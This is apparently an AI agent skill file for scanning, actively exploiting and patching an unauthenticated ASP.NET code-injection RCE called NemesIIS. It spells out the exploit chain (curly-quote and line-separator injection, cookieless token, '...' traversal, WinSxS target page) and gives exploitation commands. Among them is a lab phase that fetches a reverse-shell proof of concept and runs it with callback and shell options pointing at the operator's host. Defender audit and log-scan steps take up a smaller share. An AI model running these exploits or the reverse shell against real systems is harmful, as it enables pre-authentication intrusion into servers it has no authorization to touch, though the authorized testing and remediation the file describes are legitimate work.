---
name: artex
description: |
  Assess, test (authorized), and remediate NemesIIS (CVE-2026-142748) — the
  unauthenticated RCE in classic ASP.NET dynamic compilation (.NET Framework 3.5 and
  4.6.2-4.8.1), exploitable with a single crafted GET request and fixed by the
  .NET Framework 2026-12-08 cumulative update. Use when the user mentions NemesIIS,
  CVE-2026-142748, ASP.NET code injection, IIS RCE from a URL path, asks to scan or
  audit IIS/ASP.NET estates for this vulnerability, or asks how to verify the
  December 2026 .NET Framework patch. Authorized targets only — lab environments or
  systems owned/explicitly authorized.
---

# Artex — NemesIIS (CVE-2026-142748)

## The bug in one minute

ASP.NET embeds the page's physical path in generated VB `#ExternalSource("C:\...p.aspx",1)`
unescaped. Curly quotes (U+201C/201D — legal in Windows paths) close the string; U+2028
is a line separator. A crafted GET injects VB.NET into a WinSxS Web Administration Tool
`default.aspx` (no language directive → compiled as VB.NET); it runs in `Shared Sub New`
during compilation — **before any page or authentication code**. Chain: cookieless token
`/(X(A))/` + legacy `...` traversal + a long-path check gap reach the WinSxS page
universally. Affected: classic ASP.NET on .NET 3.5 / 4.6.2–4.8.1, Windows Server
2012–2025. ASP.NET Core unaffected. Fixed by the **.NET Framework** 2026-12-08
cumulative update (System.Web.dll 4.8.4813.0 / 4.8.9366.0 / 4.7.4152.0) — **not** the
same-day Windows OS update.

## Workflow

### Phase A — safe mapping (no exploit traffic; run this first, always)
```bash
python3 pocs/Nemesiis.py -l targets.txt            # or -t IP / hostname
```
Per endpoint: HTTP discovery (80/443/8080/8443/8530/8531) → IIS/ASP.NET fingerprint →
**patch map** (reads `System.Web.dll` build from detailed error pages, classifies vs the
fixed builds above). No exploitation happens in this phase.

### Phase B — nuclei sweep (optional second opinion)
```bash
nuclei -l targets.txt -t nuclei/ -severity critical,info
```
`CVE-2026-142748.yaml` = marker detection (46 WinSxS payload variants, byte-identical to
the upstream PoC, stop-at-first-match). `CVE-2026-142748-build.yaml` = passive build
disclosure for patch triage.

### Phase C — active confirmation (gated: `--authorized` flag asserts scope)
```bash
python3 pocs/Nemesiis.py -l candidates.txt --authorized --delay 0.8
```
Detection = body marker `NEMESIIS-RCE:<MachineName>` OR `X-NemesIIS:<nonce>` header (the
header survives body-rewriting CDNs). Stop conditions: 2×400 (patched/rejected — the
`who_sent_400` triage names the component), 3×403 (WAF shape block). A WAF block is
"can't test from here", not "not vulnerable".

### Phase D — full-RCE depth proof (lab machines only)
For HTB-style labs or owned VMs, fetch the author's validated reverse-shell variant and
demonstrate shell access as the application-pool identity:
```bash
./pocs/fetch-lab-poc.sh
python3 pocs/poc-htb-rce.py --target http://<lab-vm> --callback <you>:8000 \
    --shell <you>:4444 --run "hostname && whoami"
```
Expect `500` on the request (the initializer runs, then ASP.NET raises its "leading .."
error) and a shell as `iis apppool\...`. Lab machines only — bug-bounty reports are
satisfied by the marker evidence.

### Phase E — evidence & report
Vulnerable hosts auto-produce: `request.txt` (exact GET), `response.txt` (marker/header),
`verdict.txt` (MachineName, nonce, SHA-256, UTC), plus run-wide `results.csv` +
`summary.md`. Impact statement: unauthenticated code execution in the application-pool
context, pre-auth. Remediation line: .NET Framework Dec-2026 cumulative (not the OS
update); `UseLegacyPathHandling=false` alone is ineffective without
`targetFramework ≥ 4.6.2`.

## Defender tooling

```powershell
defender\Check-NemesIIS.ps1                        # full audit + exact fixes
defender\Check-NemesIIS.ps1 -ScanLogs              # + IIS log scan for attempts
python3 defender/scan-iis-logs.py --logs <dir>     # cross-platform log scan
```
Checks: `System.Web.dll` file version (x64+x86) vs fixed builds, KB presence, WinSxS
target-page presence, per-site `targetFramework`/`defaultLanguage`/
`runAllManagedModulesForAllRequests`, exploitation indicators in IIS logs
(`%E2%80%9C/9D`, `%E2%80%A8`, cookieless tokens, `...` traversal).

## Hard rules

- Authorized scope only: lab environments and systems owned or explicitly authorized.
- Sequential, rate-limited, quiet hours. Stop and notify on anomalies.
- The bundled PoC payload is marker-only by design (no command execution, no file
  writes); the reverse-shell variant is fetched separately and stays on lab machines.
- Report the honest validation state: payload upstream-validated on real Windows;
  wrapper conformance-tested (`lab/validate.py`); real-IIS acceptance criteria in
  `docs/validation-checklist.md`.
